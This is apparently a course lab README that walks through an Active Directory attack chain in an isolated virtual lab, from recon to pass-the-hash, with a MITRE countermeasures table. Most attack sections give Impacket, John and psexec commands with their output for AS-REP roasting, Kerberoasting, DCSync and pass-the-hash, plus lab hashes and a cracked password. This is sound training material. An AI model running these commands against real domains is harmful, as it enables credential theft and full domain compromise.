<p align="center">
  <strong>TP Ethical Hacking — Attaques Active Directory</strong>
</p>

<p align="center">
  <em>Full Active Directory penetration testing lab — from reconnaissance to domain compromise</em>
</p>

<p align="center">
  <a href="#lab-architecture">Architecture</a> &bull;
  <a href="#attack-chain">Attack Chain</a> &bull;
  <a href="#partie-1--reconnaissance">Recon</a> &bull;
  <a href="#partie-2--protocol-analysis">Protocol</a> &bull;
  <a href="#partie-3--as-rep-roasting">AS-REP</a> &bull;
  <a href="#partie-4--pass-the-hash">PtH</a> &bull;
  <a href="#partie-5--kerberoasting">Kerberoast</a> &bull;
  <a href="#partie-6--dcsync">DCSync</a> &bull;
  <a href="#partie-7--countermeasures-mitre-attck">Defenses</a>
</p>

---

## Overview

This repository documents a complete Active Directory attack chain executed in an isolated virtual lab. Each phase is backed by a screenshot proving successful execution. The attack progresses through 7 stages, escalating from unauthenticated enumeration to full domain compromise via SYSTEM shell on the domain controller.

**Techniques covered:** Nmap reconnaissance, LDAP/SMB enumeration, Kerberos protocol analysis, AS-REP Roasting (T1558.004), Pass-the-Hash (T1550.002), Kerberoasting (T1558.003), DCSync (T1003.006).

---

## Attack Chain

```
                  ┌──────────────────────┐
                  │   RECONNAISSANCE     │
                  │  Nmap · LDAP · SMB   │
                  └──────────┬───────────┘
                             │
              ┌──────────────┼──────────────┐
              ▼              ▼              ▼
     ┌────────────┐  ┌────────────┐  ┌────────────┐
     │  AS-REP    │  │ Kerbero-   │  │  DCSync    │
     │  Roasting  │  │ asting     │  │            │
     │ asrep_user │  │ svc_sql    │  │ dcsync_user│
     └─────┬──────┘  └─────┬──────┘  └─────┬──────┘
           │               │               │
           ▼               ▼               ▼
     Cracked pwd     Cracked pwd     Admin NTLM hash
                                           │
                                           ▼
                                   ┌────────────────┐
                                   │ PASS-THE-HASH   │
                                   │ PsExec → SYSTEM │
                                   │ on DC01         │
                                   └────────────────┘
                                           │
                                           ▼
                                  DOMAIN COMPROMISED
```

---

## Lab Architecture

| Machine | OS | IP | Role |
|---------|----|----|------|
| **DC01** | Windows Server 2022 | `10.10.10.10` | Domain Controller (`tp.local`) |
| **SRV01** | Windows Server 2022 | `10.10.10.20` | File Server (domain member) |
| **Kali** | Kali Linux 2026.2 | `10.10.10.100` | Attacker |

**Network:** Isolated VirtualBox host-only adapter (`10.10.10.0/24`) — zero internet exposure.

### Misconfigured AD Accounts

| Account | Purpose | Vulnerability |
|---------|---------|---------------|
| `etudiant` | Standard user | Pivot account (valid creds for auth) |
| `asrep_user` | AS-REP Roasting target | `DONT_REQUIRE_PREAUTH` — hash extractable without auth |
| `svc_sql` | Kerberoasting target | SPN `MSSQLSvc/SRV01.tp.local:1433` — TGS hash requestable |
| `dcsync_user` | DCSync target | `Replicating Directory Changes` ACL — can dump all hashes |

<p align="center">
  <img src="screenshots/dc01_ad_accounts.png" width="700" alt="DC01 AD Accounts"/>
  <br><em>DC01 — AD accounts with SPN and PreAuth properties</em>
</p>

<p align="center">
  <img src="screenshots/srv01_config_done.png" width="700" alt="SRV01 Configuration"/>
  <br><em>SRV01 — File server joined to tp.local</em>
</p>

<p align="center">
  <img src="screenshots/kali_config_done.png" width="700" alt="Kali Configuration"/>
  <br><em>Kali — Attacker with Impacket toolkit ready</em>
</p>

---

## Partie 1 — Reconnaissance

### 1.1 Network Scanning

Full TCP service scan to map the attack surface.

```bash
nmap -sT -sV -p- 10.10.10.10 10.10.10.20
```

**DC01 — Key services:**

| Port | Service | Offensive Value |
|------|---------|----------------|
| 88/tcp | Kerberos | AS-REP Roasting, Kerberoasting |
| 135/tcp | MSRPC | RPC enumeration |
| 389/tcp | LDAP | AD user/group/ACL enumeration |
| 445/tcp | SMB | Share access, PsExec lateral movement |
| 636/tcp | LDAPS | Encrypted LDAP queries |

**SRV01:** Ports 135 (MSRPC) and 445 (SMB) open.

<p align="center">
  <img src="screenshots/partie1_nmap.png" width="700" alt="Nmap Results"/>
  <br><em>Nmap scan — open ports on DC01 and SRV01</em>
</p>

### 1.2 Active Directory Enumeration

Using Impacket to enumerate users, service accounts, and pre-auth misconfigurations.

```bash
# All domain users
impacket-GetADUsers tp.local/etudiant -dc-ip 10.10.10.10 -all

# Accounts with SPNs (Kerberoastable)
impacket-GetUserSPNs tp.local/etudiant -dc-ip 10.10.10.10

# Accounts without pre-auth (AS-REP Roastable)
impacket-GetNPUsers tp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10
```

**Findings:**
- **7 accounts** enumerated (Administrator, Guest, krbtgt, etudiant, asrep_user, svc_sql, dcsync_user)
- `svc_sql` → SPN `MSSQLSvc/SRV01.tp.local:1433` → **Kerberoastable**
- `asrep_user` → `DONT_REQUIRE_PREAUTH` → **AS-REP Roastable**

<p align="center">
  <img src="screenshots/partie1_getadusers2.png" width="700" alt="GetADUsers"/>
  <br><em>GetADUsers — 7 domain accounts enumerated</em>
</p>

<p align="center">
  <img src="screenshots/partie1_spn_npusers.png" width="700" alt="SPN and NP Users"/>
  <br><em>GetUserSPNs (svc_sql) and GetNPUsers (asrep_user) — targets identified</em>
</p>

### 1.3 SMB Share Enumeration

```bash
impacket-smbclient tp.local/etudiant@SRV01.tp.local -dc-ip 10.10.10.10
```

**Shares:** `ADMIN$`, `C$`, `Confidentiel`, `IPC$`, `Partage`

Retrieved `flag.txt` from the `Partage` share:

```
FLAG{SMB_SHARE_FOUND}
```

<p align="center">
  <img src="screenshots/partie1_smb_flag.png" width="700" alt="SMB Flag"/>
  <br><em>SMB — flag.txt recovered from Partage share</em>
</p>

---

## Partie 2 — Protocol Analysis

Captured and analyzed a live Kerberos authentication exchange using `tcpdump` and `tshark`.

```bash
# Capture
sudo tcpdump -i eth0 -c 100 -w /tmp/cap.pcap host 10.10.10.10 &

# Generate Kerberos AS exchange
impacket-getTGT tp.local/etudiant -dc-ip 10.10.10.10

# Analyze
tshark -r /tmp/cap.pcap -Y kerberos
tshark -r /tmp/cap.pcap -q -z io,phs
```

### Kerberos AS Exchange

| Step | Direction | Message | Detail |
|------|-----------|---------|--------|
| 1 | Client → KDC | `AS-REQ` | Initial request (no pre-auth data) |
| 2 | KDC → Client | `KRB-ERROR` | `KRB5KDC_ERR_PREAUTH_REQUIRED` |
| 3 | Client → KDC | `AS-REQ` | Resent with encrypted timestamp |
| 4 | KDC → Client | `AS-REP` | TGT granted → `etudiant.ccache` |

**Stats:** 26 frames — 8 ARP, 18 TCP, 4 Kerberos (2391 bytes)

<p align="center">
  <img src="screenshots/partie2_kerberos.png" width="700" alt="Kerberos Capture"/>
  <br><em>tshark — Kerberos AS-REQ/AS-REP exchange</em>
</p>

<p align="center">
  <img src="screenshots/partie2_protocols.png" width="700" alt="Protocol Hierarchy"/>
  <br><em>Protocol hierarchy — Kerberos over TCP</em>
</p>

---

## Partie 3 — AS-REP Roasting

**MITRE ATT&CK:** [T1558.004](https://attack.mitre.org/techniques/T1558/004/) — Steal or Forge Kerberos Tickets: AS-REP Roasting

Exploits `asrep_user` whose Kerberos pre-authentication is disabled. The KDC returns an AS-REP encrypted with the user's password hash — crackable offline.

### 3.1 Hash Extraction

```bash
impacket-GetNPUsers tp.local/ -usersfile users.txt -no-pass \
  -dc-ip 10.10.10.10 -format hashcat -outputfile asrep2.txt
```

**Captured:** `$krb5asrep$23$asrep_user@TP.LOCAL:...`

<p align="center">
  <img src="screenshots/partie3_asrep.png" width="700" alt="AS-REP Hash"/>
  <br><em>GetNPUsers — AS-REP hash extracted for asrep_user</em>
</p>

### 3.2 Offline Cracking

```bash
john --wordlist=wordlist2.txt asrep2.txt --format=krb5asrep
john --show asrep2.txt
```

**Cracked:** `P@ssw0rd2026`

```
$krb5asrep$23$asrep_user@TP.LOCAL:P@ssw0rd2026
1 password hash cracked, 0 left
```

<p align="center">
  <img src="screenshots/partie3_final.png" width="700" alt="AS-REP Cracked"/>
  <br><em>John the Ripper — AS-REP hash cracked</em>
</p>

---

## Partie 4 — Pass-the-Hash

**MITRE ATT&CK:** [T1550.002](https://attack.mitre.org/techniques/T1550/002/) — Use Alternate Authentication Material: Pass the Hash

Using the Administrator NTLM hash (extracted via DCSync) to authenticate without the plaintext password.

```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:65abc3ba5663c1792aaa0ecc9aeb6912 \
  tp.local/Administrator@10.10.10.10 whoami
```

**Result:** `nt authority\system` — full SYSTEM access on DC01. **Domain compromised.**

<p align="center">
  <img src="screenshots/partie4_pth_clean.png" width="700" alt="Pass the Hash"/>
  <br><em>PsExec — SYSTEM shell on DC01 via Pass-the-Hash</em>
</p>

---

## Partie 5 — Kerberoasting

**MITRE ATT&CK:** [T1558.003](https://attack.mitre.org/techniques/T1558/003/) — Steal or Forge Kerberos Tickets: Kerberoasting

Targets `svc_sql` with SPN `MSSQLSvc/SRV01.tp.local:1433`. Any authenticated user can request a TGS ticket, which is encrypted with the service account's hash — crackable offline.

### 5.1 TGS Hash Extraction

```bash
impacket-GetUserSPNs tp.local/etudiant -dc-ip 10.10.10.10 -request \
  -outputfile kerb2.txt
```

**Captured:** `$krb5tgs$23$*svc_sql$TP.LOCAL$MSSQLSvc/SRV01.tp.local~1433*$...`

<p align="center">
  <img src="screenshots/partie5_kerberoast.png" width="700" alt="Kerberoast Hash"/>
  <br><em>GetUserSPNs — TGS hash for svc_sql</em>
</p>

### 5.2 Offline Cracking

```bash
john --wordlist=wordlist2.txt kerb2.txt --format=krb5tgs
```

**Cracked:** `P@ssw0rd2026`

<p align="center">
  <img src="screenshots/partie5_crack.png" width="700" alt="Kerberoast Cracked"/>
  <br><em>John the Ripper — TGS hash cracked for svc_sql</em>
</p>

---

## Partie 6 — DCSync

**MITRE ATT&CK:** [T1003.006](https://attack.mitre.org/techniques/T1003/006/) — OS Credential Dumping: DCSync

Exploits `dcsync_user` with `Replicating Directory Changes` permissions to simulate domain controller replication and extract all password hashes.

```bash
impacket-secretsdump tp.local/dcsync_user@10.10.10.10 -just-dc-user Administrator
```

**Extracted Administrator credentials:**

| Type | Value |
|------|-------|
| NTLM | `aad3b435b51404eeaad3b435b51404ee:65abc3ba5663c1792aaa0ecc9aeb6912` |
| AES-256 | `a2ba261aca26f807a87f96719d5c3d4e04a9d049feb97d026751dd54b47556b80` |

<p align="center">
  <img src="screenshots/partie6_dcsync2.png" width="700" alt="DCSync"/>
  <br><em>secretsdump — Administrator NTLM hash via DCSync</em>
</p>

---

## Partie 7 — Countermeasures (MITRE ATT&CK)

| Technique | ID | Attack Vector | Defense |
|-----------|----|--------------|---------|
| **AS-REP Roasting** | [T1558.004](https://attack.mitre.org/techniques/T1558/004/) | `GetNPUsers` → offline crack | Enforce pre-auth on all accounts. Passwords > 25 chars. Monitor Event ID 4768. |
| **Pass-the-Hash** | [T1550.002](https://attack.mitre.org/techniques/T1550/002/) | `PsExec` with NTLM hash | Disable NTLM, enforce Kerberos. Credential Guard. Least privilege. Monitor Event 4624 type 3. |
| **Service Execution** | [T1569.002](https://attack.mitre.org/techniques/T1569/002/) | Remote exec via PsExec | Restrict remote admin. Monitor Event 7045 (service creation). LAPS. |
| **Kerberoasting** | [T1558.003](https://attack.mitre.org/techniques/T1558/003/) | `GetUserSPNs` → offline crack | gMSA for service accounts. AES-only (disable RC4). Monitor Event 4769. |
| **DCSync** | [T1003.006](https://attack.mitre.org/techniques/T1003/006/) | `secretsdump` replication | Restrict replication ACLs. Monitor Event 4662. AD tiering model. |

---

## Tools

| Tool | Purpose |
|------|---------|
| [Nmap](https://nmap.org/) | Network reconnaissance and service detection |
| [Impacket](https://github.com/fortra/impacket) | AD enumeration, Kerberos attacks, remote execution |
| [John the Ripper](https://www.openwall.com/john/) | Offline password hash cracking |
| [tcpdump](https://www.tcpdump.org/) / [tshark](https://www.wireshark.org/) | Network capture and protocol analysis |

## References

- [MITRE ATT&CK — Credential Access](https://attack.mitre.org/tactics/TA0006/)
- [Impacket Documentation](https://github.com/fortra/impacket)
- [HackTricks — AD Methodology](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- [adsecurity.org — AD Attack & Defense](https://adsecurity.org/)

---

> **Disclaimer:** This project was conducted in an isolated virtual lab for educational purposes only.
